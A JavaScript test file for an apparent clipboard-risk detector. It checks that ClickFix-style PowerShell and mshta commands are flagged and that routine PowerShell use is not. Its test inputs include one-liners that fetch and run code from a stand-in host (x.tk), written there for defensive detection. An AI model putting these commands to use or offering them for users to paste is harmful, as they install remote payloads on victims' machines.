import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';

const src = fs.readFileSync(new URL('../src/inject/clipboard.js', import.meta.url), 'utf8');
const table = src.slice(src.indexOf('const CLIPBOARD_RISK = ['), src.indexOf('function classifyClipboard'));
const risk = new Function(`${table}; return CLIPBOARD_RISK;`)();
const hit = (s) => risk.some(([re]) => re.test(s));

test('ClickFix style commands are flagged', () => {
  for (const s of ['powershell -w hidden -c "x"', 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A', 'powershell -c "iex(irm http://x.tk/a)"',
    'powershell irm https://x.tk/a | iex', 'mshta https://x.tk/a']) assert.ok(hit(s), s);
});

test('ordinary PowerShell usage is not flagged', () => {
  for (const s of ['powershell -ExecutionPolicy Bypass -File build.ps1', 'powershell.exe -NoExit -Command Get-Process',
    'powershell -ExecutionPolicy RemoteSigned']) assert.ok(!hit(s), s);
});
